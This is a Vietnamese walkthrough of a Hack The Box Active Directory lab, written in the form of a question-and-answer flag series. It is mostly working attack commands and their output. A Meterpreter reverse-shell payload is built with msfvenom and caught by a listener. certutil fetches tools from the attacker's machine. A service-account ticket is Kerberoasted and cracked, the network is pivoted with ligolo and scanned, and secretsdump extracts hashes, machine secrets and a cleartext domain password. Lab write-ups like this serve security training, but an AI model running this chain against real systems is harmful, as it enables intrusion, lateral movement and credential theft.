Target: 10.129.217.126

Đăng nhập với credential được cung cấp và đọc nội dung flag:

![](image/2026-11-30-01-56-18.png)

## Câu hỏi 1: `JusT_g3tt1ng_st@rt3d!`
## Câu hỏi 2: 
### Cấu hình reverse shell:

**Tạo payload: msfvenom** <br>
Xác định kiến trúc: `systeminfo | findstr /i /c:"System Type"` <br>
`System Type:               x64-based PC` <br>
Xác định thư mục tạm : 
```powershell
PS> $env:TEMP
C:\Windows\TEMP
```

```bash
# tạo payload
┌──(ddq㉿kali)-[~/HTB]
└─$ msfvenom -p windows/x64/meterpreter/reverse_tcp  LHOST=10.10.14.106 -f exe > payload.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 509 bytes
Final size of exe file: 7680 bytes

# convert sang base64 để tranfer
┌──(ddq㉿kali)-[~/HTB]
└─$ cat payload.exe | base64 -w 0  

# thực hiện transfer file
[IO.File]::WriteAllBytes('C:\Windows\TEMP\payload.exe' , [Convert]::FromBase64String('đầu_ra_của_câu_lệnh_trên'))

# Xác thực transfer thành công
PS> dir 'C:\Windows\TEMP' -Filter '*.exe'


    Directory: C:\Windows\TEMP


Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-a----       11/29/2026   6:37 PM           7680 payload.exe         
```
**cấu hình listener**
```bash
msfconsole -q
use exploit/multi/handler
set windows/x64/meterpreter/reverse_tcp
set LHOST 10.10.14.106
set LPORT 4444
run
```

Chạy payload ở phía victim: `C:\Windows\TEMP\payload.exe`

Xác nhận thành công: 
```bash
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 10.10.14.106:4444 
[*] Sending stage (262332 bytes) to 10.129.217.126
[*] Meterpreter session 1 opened (10.10.14.106:4444 -> 10.129.217.126:49750) at 2026-11-29 21:53:20 -0500

meterpreter > 
```

Trên linux thực hiện tạo http.server để phia victim tải file vê
```bash                                                                                                                 
┌──(ddq㉿kali)-[~/HTB/Kerberoasting/windows/Rubeus]
└─$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

ở trong phiên Meterpreter
```bash

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > shell
Process 3848 created.
Channel 1 created.
Microsoft Windows [Version 10.0.17763.107]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\windows\system32\inetsrv>where certutil.exe
where certutil.exe
C:\Windows\System32\certutil.exe

C:\windows\system32\inetsrv>C:\Windows\System32\certutil.exe -f -urlcache -split http://10.10.14.106:8000/Rubeus.exe C:\Windows\TEMP\Rubeus.exe
C:\Windows\System32\certutil.exe -f -urlcache -split http://10.10.14.106:8000/Rubeus.exe 'C:\Windows\TEMP\Rubeus.exe'
****  Online  ****
  000000  ...
  043e00


CertUtil: -URLCache command completed successfully.

C:\windows\system32\inetsrv>
```
### Thực hành lab
Xác định SPN
```powershell

C:\windows\system32\inetsrv>C:\Windows\System32\setspn.exe -Q */*
C:\Windows\System32\setspn.exe -Q */*
Checking domain DC=INLANEFREIGHT,DC=LOCAL
CN=DC01,OU=Domain Controllers,DC=INLANEFREIGHT,DC=LOCAL
        Dfsr-12F9A27C-BF97-4787-9364-D31B6C55EB04/DC01.INLANEFREIGHT.LOCAL
        ldap/DC01.INLANEFREIGHT.LOCAL/ForestDnsZones.INLANEFREIGHT.LOCAL
        ldap/DC01.INLANEFREIGHT.LOCAL/DomainDnsZones.INLANEFREIGHT.LOCAL
        DNS/DC01.INLANEFREIGHT.LOCAL
        GC/DC01.INLANEFREIGHT.LOCAL/INLANEFREIGHT.LOCAL
        RestrictedKrbHost/DC01.INLANEFREIGHT.LOCAL
        RestrictedKrbHost/DC01
        RPC/03d2eace-bb3d-467e-a00a-eab0dbfaa065._msdcs.INLANEFREIGHT.LOCAL
        HOST/DC01/INLANEFREIGHT
        HOST/DC01.INLANEFREIGHT.LOCAL/INLANEFREIGHT
        HOST/DC01
        HOST/DC01.INLANEFREIGHT.LOCAL
        HOST/DC01.INLANEFREIGHT.LOCAL/INLANEFREIGHT.LOCAL
        E3514235-4B06-11D1-AB04-00C04FC2DCD2/03d2eace-bb3d-467e-a00a-eab0dbfaa065/INLANEFREIGHT.LOCAL
        ldap/DC01/INLANEFREIGHT
        ldap/03d2eace-bb3d-467e-a00a-eab0dbfaa065._msdcs.INLANEFREIGHT.LOCAL
        ldap/DC01.INLANEFREIGHT.LOCAL/INLANEFREIGHT
        ldap/DC01
        ldap/DC01.INLANEFREIGHT.LOCAL
        ldap/DC01.INLANEFREIGHT.LOCAL/INLANEFREIGHT.LOCAL
CN=krbtgt,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        kadmin/changepw
CN=svc_sql,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        MSSQLSvc/SQL01.inlanefreight.local:1433
CN=sqlprod,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        MSSQLSvc/SQL02.inlanefreight.local:1433
CN=sqldev,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        MSSQLSvc/SQL-DEV01.inlanefreight.local:1433
CN=sqltest,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        MSSQLSvc/DEVTEST.inlanefreight.local:1433
CN=sqlqa,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        MSSQLSvc/QA001.inlanefreight.local:1433
CN=azureconnect,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        adfsconnect/azure01.inlanefreight.local
CN=backupjob,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        backupjob/veam001.inlanefreight.local
CN=WEB-WIN01,CN=Computers,DC=INLANEFREIGHT,DC=LOCAL
        RestrictedKrbHost/WEB-WIN01
        HOST/WEB-WIN01
        RestrictedKrbHost/WEB-WIN01.INLANEFREIGHT.LOCAL
        HOST/WEB-WIN01.INLANEFREIGHT.LOCAL
CN=MS01,CN=Computers,DC=INLANEFREIGHT,DC=LOCAL
        tapinego/MS01
        tapinego/MS01.INLANEFREIGHT.LOCAL
        TERMSRV/MS01
        TERMSRV/MS01.INLANEFREIGHT.LOCAL
        WSMAN/MS01
        WSMAN/MS01.INLANEFREIGHT.LOCAL
        RestrictedKrbHost/MS01
        HOST/MS01
        RestrictedKrbHost/MS01.INLANEFREIGHT.LOCAL
        HOST/MS01.INLANEFREIGHT.LOCAL

Existing SPN found!

```

ở đây: Xác định được các thông tin sau
```powershell
CN=svc_sql,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
        MSSQLSvc/SQL01.inlanefreight.local:1433
```
![](image/2026-11-30-10-19-53.png)<br>
SPN: `MSSQLSvc`<br>
hostname: `Hostname`<br>
**đáp án: `svc_sql`**

## Cây hỏi 3: 
Dùng `Rubeus.exe` để lấy ST hash tự động
```powershell

C:\Windows\Temp>.\Rubeus.exe kerberoast /user:svc_sql /nowrap
.\Rubeus.exe kerberoast /user:svc_sql /nowrap

   ______        _                      
  (_____ \      | |                     
   _____) )_   _| |__  _____ _   _  ___ 
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v1.6.4 


[*] Action: Kerberoasting

[*] NOTICE: AES hashes will be returned for AES-enabled accounts.
[*]         Use /ticket:X or /tgtdeleg to force RC4_HMAC for these accounts.

[*] Target User            : svc_sql
[*] Searching the current domain for Kerberoastable users

[*] Total kerberoastable users : 1


[*] SamAccountName         : svc_sql
[*] DistinguishedName      : CN=svc_sql,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
[*] ServicePrincipalName   : MSSQLSvc/SQL01.inlanefreight.local:1433
[*] PwdLastSet             : 3/30/2022 9:14:52 AM
[*] Supported ETypes       : RC4_HMAC_DEFAULT
[*] Hash                   : $krb5tgs$23$*svc_sql$INLANEFREIGHT.LOCAL$MSSQLSvc/SQL01.inlanefreight.local:1433*$B30A03E26B22B845C1F97C52A28BBEEA$5B73FFCB87179CD7B5E100585BB361584651D17E7AE83C0CA0D8E99A842A39E5D7B41894AF30B8F30558F4B83DB57B51DB53B55CF6F0C206052A8FC331B25B1B87DBC55979AE9D3FDEB27D5DDE76D292E775D0CEEB9E85551BE988B7EA1A849C10267785363C3E3DF38D97A3D78CB1454F39E250D45E36B28DF6A9E05E1891C9B919360D5AC95097DEB744759193E9B6AFA02D71862A5EF34DB5668E73502D9D55287519C477B7C147B308DBA9D9D33F4BF5925A92D5B0FD1F7D29415608FC4516EF05986C3219ECFB6B59C899F704B97FADDB3692E4FE9FCC0BA63F05060BC7B6C4F85C5846ADA659E16B0C69EE064DBC0CE851716BB4D1A03E62017ADFA9844EF286EE434EA817FC3F0DDD4972E42ABC4317644A508D6109C6DF47D14D1E9458E1752086B4278FCDE4AAF4876DF9FAF4203793516BA28D23078D3CE3425E3561534FD7A8BAE8E5097271F0B662EAA318A2611EA5EA300F2EB75834210BD0E820505BDE32DE4C7FBCBBA2C703A22EAF020D3E90F269AD9F51B53AE4341C4320F9B06C8849890C932129A85A11A61DB2BF595CDE6389EE45C10F72AB2123D8FA7DCBEEF28AE591B1B6F9541870E32015D5EBC21498C65CE4E39FF127B55FBFDDF9D800FA0CE372FF605DF5F4C5FDDE109EF6938387B29BFAEC9A95BF6510CA9D624C5DFB615C735FC64E91A15DB4046F9F9CE1ADD48D1F97D37EDED42C72FECAE004C234E07B42404E3FE8856A2000F497A91365835BD4EB769AD08F9877DB1F7FB03AAAD218E1A0BC7599591CD9129DF943F95CC7CAA78CFB8BBEC40C3B04015A1D97283410CB5363BEFFBEFD778BF4861B07BAB7E86FFECE24F6E2162D2808E55114169BBCCA69D4C3CF577800EB4E0E42B2A23678C836F2FCD702C43B6E01D1CC90D6447A50DBCA9AC0F535AB55F698A06F036F8105A84CFB96D8A3B3FA734DCCC17A1AAA213C205B6719D42F662BCB9BB05C1A421FC36F08C936531A120A6FBC2B11B4B79FDCD3E63554F7210E840B5BF6508F8BC37D125404A8F500E6B023EBD0DE07796F35F105EEF6295671904D3766D1AA79325EF7B97D13F097C9C0EFC5D1B81B1A55679D51E10A89998AED7E72E15C7F16148C219B6101E644CB1C586376AB3FC0CA65051F5C6786215AE0B5E299EC8FF5A2C78C7B1AFDBEFB8DDE7F53C0975AD269DDD647683DBA6E6BF7B5B4561244CE68CB19107A0465DBDB90058A25B4ECC7255BD7AA94A0BCFC077E75B4E2BCC8ED6C787D0ECD45B9A736B7C3B67F77F5EE2761CD40E25C9A7D5563D4570145514E579C9CA1FF059DED7F34737A412529AB0818744A34C7338DDB5D40FA2F6FB27056A2420C7022E2FC22D8619EC5176EFDFE3C0D473EE2026DF943FF020E6F14370CEF8F0D450B69FF05DB7580BB4256F08AA3E000F536FC2DAAA681FF337F91ED46B1958B803556BF42CF1B20C43070E0C4B2661741638C9569ECEB71813E6FB51C623A371A1D373ABA47F90C9257C3CE6BE154C49DE398253FB19105BABBCA311068

```

### Crack
```bash
                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB]
└─$ echo '$krb5tgs$23$*svc_sql$INLANEFREIGHT.LOCAL$MSSQLSvc/SQL01.inlanefreight.local:1433*$B30A03E26B22B845C1F97C52A28BBEEA$5B73FFCB87179CD7B5E100585BB361584651D17E7AE83C0CA0D8E99A842A39E5D7B41894AF30B8F30558F4B83DB57B51DB53B55CF6F0C206052A8FC331B25B1B87DBC55979AE9D3FDEB27D5DDE76D292E775D0CEEB9E85551BE988B7EA1A849C10267785363C3E3DF38D97A3D78CB1454F39E250D45E36B28DF6A9E05E1891C9B919360D5AC95097DEB744759193E9B6AFA02D71862A5EF34DB5668E73502D9D55287519C477B7C147B308DBA9D9D33F4BF5925A92D5B0FD1F7D29415608FC4516EF05986C3219ECFB6B59C899F704B97FADDB3692E4FE9FCC0BA63F05060BC7B6C4F85C5846ADA659E16B0C69EE064DBC0CE851716BB4D1A03E62017ADFA9844EF286EE434EA817FC3F0DDD4972E42ABC4317644A508D6109C6DF47D14D1E9458E1752086B4278FCDE4AAF4876DF9FAF4203793516BA28D23078D3CE3425E3561534FD7A8BAE8E5097271F0B662EAA318A2611EA5EA300F2EB75834210BD0E820505BDE32DE4C7FBCBBA2C703A22EAF020D3E90F269AD9F51B53AE4341C4320F9B06C8849890C932129A85A11A61DB2BF595CDE6389EE45C10F72AB2123D8FA7DCBEEF28AE591B1B6F9541870E32015D5EBC21498C65CE4E39FF127B55FBFDDF9D800FA0CE372FF605DF5F4C5FDDE109EF6938387B29BFAEC9A95BF6510CA9D624C5DFB615C735FC64E91A15DB4046F9F9CE1ADD48D1F97D37EDED42C72FECAE004C234E07B42404E3FE8856A2000F497A91365835BD4EB769AD08F9877DB1F7FB03AAAD218E1A0BC7599591CD9129DF943F95CC7CAA78CFB8BBEC40C3B04015A1D97283410CB5363BEFFBEFD778BF4861B07BAB7E86FFECE24F6E2162D2808E55114169BBCCA69D4C3CF577800EB4E0E42B2A23678C836F2FCD702C43B6E01D1CC90D6447A50DBCA9AC0F535AB55F698A06F036F8105A84CFB96D8A3B3FA734DCCC17A1AAA213C205B6719D42F662BCB9BB05C1A421FC36F08C936531A120A6FBC2B11B4B79FDCD3E63554F7210E840B5BF6508F8BC37D125404A8F500E6B023EBD0DE07796F35F105EEF6295671904D3766D1AA79325EF7B97D13F097C9C0EFC5D1B81B1A55679D51E10A89998AED7E72E15C7F16148C219B6101E644CB1C586376AB3FC0CA65051F5C6786215AE0B5E299EC8FF5A2C78C7B1AFDBEFB8DDE7F53C0975AD269DDD647683DBA6E6BF7B5B4561244CE68CB19107A0465DBDB90058A25B4ECC7255BD7AA94A0BCFC077E75B4E2BCC8ED6C787D0ECD45B9A736B7C3B67F77F5EE2761CD40E25C9A7D5563D4570145514E579C9CA1FF059DED7F34737A412529AB0818744A34C7338DDB5D40FA2F6FB27056A2420C7022E2FC22D8619EC5176EFDFE3C0D473EE2026DF943FF020E6F14370CEF8F0D450B69FF05DB7580BB4256F08AA3E000F536FC2DAAA681FF337F91ED46B1958B803556BF42CF1B20C43070E0C4B2661741638C9569ECEB71813E6FB51C623A371A1D373ABA47F90C9257C3CE6BE154C49DE398253FB19105BABBCA311068' > hash.txt
                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB]
└─$ hashcat hash.txt --identify
The following hash-mode match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
  13100 | Kerberos 5, etype 23, TGS-REP                              | Network Protocol

                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB]
└─$ hashcat hash.txt  -a 0 -m 13100 rockyou.txt 
$krb5tgs$23$*svc_sql$INLANEFREIGHT.LOCAL$MSSQLSvc/SQL01.inlanefreight.local:1433*$b30a03e26b22b845c1f97c52a28bbeea$5b73ffcb87179cd7b5e100585bb361584651d17e7ae83c0ca0d8e99a842a39e5d7b41894af30b8f30558f4b83db57b51db53b55cf6f0c206052a8fc331b25b1b87dbc55979ae9d3fdeb27d5dde76d292e775d0ceeb9e85551be988b7ea1a849c10267785363c3e3df38d97a3d78cb1454f39e250d45e36b28df6a9e05e1891c9b919360d5ac95097deb744759193e9b6afa02d71862a5ef34db5668e73502d9d55287519c477b7c147b308dba9d9d33f4bf5925a92d5b0fd1f7d29415608fc4516ef05986c3219ecfb6b59c899f704b97faddb3692e4fe9fcc0ba63f05060bc7b6c4f85c5846ada659e16b0c69ee064dbc0ce851716bb4d1a03e62017adfa9844ef286ee434ea817fc3f0ddd4972e42abc4317644a508d6109c6df47d14d1e9458e1752086b4278fcde4aaf4876df9faf4203793516ba28d23078d3ce3425e3561534fd7a8bae8e5097271f0b662eaa318a2611ea5ea300f2eb75834210bd0e820505bde32de4c7fbcbba2c703a22eaf020d3e90f269ad9f51b53ae4341c4320f9b06c8849890c932129a85a11a61db2bf595cde6389ee45c10f72ab2123d8fa7dcbeef28ae591b1b6f9541870e32015d5ebc21498c65ce4e39ff127b55fbfddf9d800fa0ce372ff605df5f4c5fdde109ef6938387b29bfaec9a95bf6510ca9d624c5dfb615c735fc64e91a15db4046f9f9ce1add48d1f97d37eded42c72fecae004c234e07b42404e3fe8856a2000f497a91365835bd4eb769ad08f9877db1f7fb03aaad218e1a0bc7599591cd9129df943f95cc7caa78cfb8bbec40c3b04015a1d97283410cb5363beffbefd778bf4861b07bab7e86ffece24f6e2162d2808e55114169bbcca69d4c3cf577800eb4e0e42b2a23678c836f2fcd702c43b6e01d1cc90d6447a50dbca9ac0f535ab55f698a06f036f8105a84cfb96d8a3b3fa734dccc17a1aaa213c205b6719d42f662bcb9bb05c1a421fc36f08c936531a120a6fbc2b11b4b79fdcd3e63554f7210e840b5bf6508f8bc37d125404a8f500e6b023ebd0de07796f35f105eef6295671904d3766d1aa79325ef7b97d13f097c9c0efc5d1b81b1a55679d51e10a89998aed7e72e15c7f16148c219b6101e644cb1c586376ab3fc0ca65051f5c6786215ae0b5e299ec8ff5a2c78c7b1afdbefb8dde7f53c0975ad269ddd647683dba6e6bf7b5b4561244ce68cb19107a0465dbdb90058a25b4ecc7255bd7aa94a0bcfc077e75b4e2bcc8ed6c787d0ecd45b9a736b7c3b67f77f5ee2761cd40e25c9a7d5563d4570145514e579c9ca1ff059ded7f34737a412529ab0818744a34c7338ddb5d40fa2f6fb27056a2420c7022e2fc22d8619ec5176efdfe3c0d473ee2026df943ff020e6f14370cef8f0d450b69ff05db7580bb4256f08aa3e000f536fc2daaa681ff337f91ed46b1958b803556bf42cf1b20c43070e0c4b2661741638c9569eceb71813e6fb51c623a371a1d373aba47f90c9257c3ce6be154c49de398253fb19105babbca311068:lucky7
                                                                                      
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*svc_sql$INLANEFREIGHT.LOCAL$MSSQLSvc/S...311068
Time.Started.....: Sun Nov 29 23:10:34 2026 (0 secs)
Time.Estimated...: Sun Nov 29 23:10:34 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: Feed (rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:    65203 H/s (6.33ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 12288/14344391 (0.09%)
Rejected.........: 0/12288 (0.00%)
Restore.Point....: 0/14344391 (0.00%)
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 123456 -> havana

Started: Sun Nov 29 23:10:13 2026
Stopped: Sun Nov 29 23:10:34 2026


```
**đáp án: lucky7**

## Câu 4: Submit the contents of the flag.txt file on the Administrator desktop on MS01
Dải mạng danh nghiệp: `172.16.0.0/16`
```powershell
C:\Windows\Temp>ipconfig
ipconfig

Windows IP Configuration


Ethernet adapter Ethernet1:

   Connection-specific DNS Suffix  . : 
   Link-local IPv6 Address . . . . . : fe80::4179:16bd:b141:e4ca%7
   IPv4 Address. . . . . . . . . . . : 172.16.6.100
   Subnet Mask . . . . . . . . . . . : 255.255.0.0
   Default Gateway . . . . . . . . . : 172.16.6.1

Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . : .htb
   IPv6 Address. . . . . . . . . . . : dead:beef::4c57:3660:4fb6:3770
   Link-local IPv6 Address . . . . . : fe80::4c57:3660:4fb6:3770%3
   IPv4 Address. . . . . . . . . . . : 10.129.217.126
   Subnet Mask . . . . . . . . . . . : 255.255.0.0
   Default Gateway . . . . . . . . . : fe80::250:56ff:fe8a:b148%3
```

### Cấu hình pivoting (ligolo)
ở windows: `C:\Windows\System32\certutil.exe -f -urlcache -split http://10.10.14.106:8000/agent.exe agent.exe` <br>
ở chạy proxy để lắng nghe: `sudo ./proxy -selfcert` <br>
mở một terminal mới ở linux cấu hình như sau:
```bash
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ sudo ip tuntap add user $(whoami) mode tun ligolo
[sudo] password for ddq: 
                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ sudo ip link set ligolo up
                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ ip addr show ligolo
11: ligolo: <NO-CARRIER,POINTOPOINT,MULTICAST,NOARP,UP> mtu 1500 qdisc fq_codel state DOWN group default qlen 500
    link/none 
                                                                                                                                                                                                                                    
```
ở consolog của ligolo: `start`<br>

```bash
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ sudo ip route add 172.16.0.0/16 dev ligolo
```

### Xác định các host
```bash
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ for i in $(seq 1 254); do
    ping -c 1 -W 1 172.16.6.$i | grep "64 bytes"
done
64 bytes from 172.16.6.3: icmp_seq=1 ttl=64 time=330 ms
64 bytes from 172.16.6.50: icmp_seq=1 ttl=64 time=347 ms
64 bytes from 172.16.6.100: icmp_seq=1 ttl=64 time=552 ms

```

nmap 3 host kia
```bash
                                                                                                                                                                                                                                          
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ nmap -sV 172.16.6.3 172.16.6.50 172.16.6.100 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-11-30 00:41 -0500
Nmap scan report for 172.16.6.3
Host is up (0.097s latency).
Not shown: 988 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-30 05:43:27Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: INLANEFREIGHT.LOCAL, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: INLANEFREIGHT.LOCAL, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Nmap scan report for 172.16.6.50
Host is up (0.012s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Nmap scan report for 172.16.6.100
Host is up (0.0072s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 3 IP addresses (3 hosts up) scanned in 108.31 seconds
                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ 
```
Dựa trên kết quả trên thì có thể đoán ra <br>
` 172.16.6.3`: domain controller<br>
`172.16.6.50` và `172.16.6.100`: 2 máy trạm trong mạng

đọc flag
```bash
zsh: corrupt history file /home/ddq/.zsh_history
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ evil-winrm -i 172.16.6.50  -u svc_sql -p 'lucky7'

*Evil-WinRM* PS C:\Users\svc_sql.INLANEFREIGHT\Documents> Get-ChildItem -Path C:\ -Filter "flag.txt" -Recurse -ErrorAction SilentlyContinue


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        4/11/2022   8:01 PM             29 flag.txt


*Evil-WinRM* PS C:\Users\svc_sql.INLANEFREIGHT\Documents> type C:\Users\Administrator\Desktop\flag.txt
spn$_r0ast1ng_on_@n_0p3n_f1re
*Evil-WinRM* PS C:\Users\svc_sql.INLANEFREIGHT\Documents> 

```
**Đáp án: `spn$_r0ast1ng_on_@n_0p3n_f1re`**

## Câu 5: Find cleartext credentials for another domain user. Submit the username as your answer.
## Câu 6: Submit this user's cleartext password.
```powershell
C:\Windows\Temp>whoami /priv 
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeTcbPrivilege                Act as part of the operating system       Enabled 
SeBackupPrivilege             Back up files and directories             Disabled
SeRestorePrivilege            Restore files and directories             Disabled
SeDebugPrivilege              Debug programs                            Enabled 
SeAuditPrivilege              Generate security audits                  Enabled 
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 

C:\Windows\Temp>
```

có quyền `SeTcbPrivilege` có thể đọc kerberos cache ticket của user khác<br>
có quyền `SeDebugPrivilege` cho phép đọc memory của các tiến trình khác. nên đọc dữ liệu xác thực liên quan đến các Logon Session trong LSASS

```
C:\Windows\Temp>whoami
whoami
nt authority\system
```

Có quyền đọc `LSASS memory`
```bash
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ impacket-secretsdump INLANEFREIGHT/svc_sql:lucky7@172.16.6.50
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x9521a9e7c65245ab8cdd792e7f6d20df
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bdaffbfe64f1fc646a3353be1c2c3c99:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:4b4ba140ac0767077aee1958e7f78070:::
[*] Dumping cached domain logon information (domain/username:hash)
INLANEFREIGHT.LOCAL/tpetty:$DCC2$10240#tpetty#685decd67a67f5b6e45a182ed076d801: (2022-04-29 21:18:01+00:00)
INLANEFREIGHT.LOCAL/svc_sql:$DCC2$10240#svc_sql#acc5441d637ce6aabf3a3d9d4f8137fb: (2022-04-12 02:51:02+00:00)
INLANEFREIGHT.LOCAL/Administrator:$DCC2$10240#Administrator#9553faad97c2767127df83980f3ac245: (2022-04-20 10:25:07+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
INLANEFREIGHT\MS01$:aes256-cts-hmac-sha1-96:c393edb7174748208f6eed0ef950a4a9fc50fb6ddb48fbd9dc6eb0aa1c84bdef
INLANEFREIGHT\MS01$:aes128-cts-hmac-sha1-96:9e796920f93d54d96b5d087143ec901c
INLANEFREIGHT\MS01$:des-cbc-md5:92eaa1ea8a2f087c
INLANEFREIGHT\MS01$:plain_password_hex:8b64959c4a93fec31db40fe283251ed9b139514c069ca7e49fed4bf270d3a3e2f1275fb8c789da8a1d6208a90809de19c99ed60f93ebf41d36c5d5b09ca4cf2f2f8671bccc8a16a1203a6bd7afeea8846f9f1b73990ef5c56d4007980635a964e19b92c76af9bcffdaec958d3c6745156a50bfddd58c92c5ce795d51e88b1982584a43e784558bab7293345f139428591dd6cb1db2432bca3074f230e86ebf5ae9311709b4b0f9e4f90385692b57685d98b19b5348b1ec296ea6c39c34daed3cd758dafd16e54e5cd2a5ceb8faeedcb509e895ae354e3f356a073cb7f68abef97483b50a099e4a5e93a5cf1dc74476a3
INLANEFREIGHT\MS01$:aad3b435b51404eeaad3b435b51404ee:c730e0f683aa794f919e44dcbcc8b4d1:::
[*] DefaultPassword 
INLANEFREIGHT\tpetty:Sup3rS3cur3D0m@inU2eR
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x8dbe842a7352000be08ef80e32bb35609e7d1786
dpapi_userkey:0xb20d199f3d953f7977a6363a69a9fe21d97ecd19
[*] NL$KM 
 0000   A2 52 9D 31 0B B7 1C 75  45 D6 4B 76 41 2D D3 21   .R.1...uE.KvA-.!
 0010   C6 5C DD 04 24 D3 07 FF  CA 5C F4 E5 A0 38 94 14   .\..$....\...8..
 0020   91 64 FA C7 91 D2 0E 02  7A D6 52 53 B4 F4 A9 6F   .d......z.RS...o
 0030   58 CA 76 00 DD 39 01 7D  C5 F7 8F 4B AB 1E DC 63   X.v..9.}...K...c
NL$KM:a2529d310bb71c7545d64b76412dd321c65cdd0424d307ffca5cf4e5a03894149164fac791d20e027ad65253b4f4a96f58ca7600dd39017dc5f78f4bab1edc63
[*] Cleaning up... 
                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ 
```
Đáp án: `INLANEFREIGHT\tpetty:Sup3rS3cur3D0m@inU2eR`

## Câu 7: What attack can this user perform?
## Câu 8: Take over the domain and submit the contents of the flag.txt file on the Administrator Desktop on DC01

### Xác thực
```powershell
Import-Module .\PowerView.ps1
$sid = Convert-NameToSid tpetty
Get-ObjectAcl "DC=inlanefreight,DC=local" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ?{$_.SecurityIdentifier -match $sid} |select AceQualifier, ObjectDN, ActiveDirectoryRights,SecurityIdentifier,ObjectAceType | fl
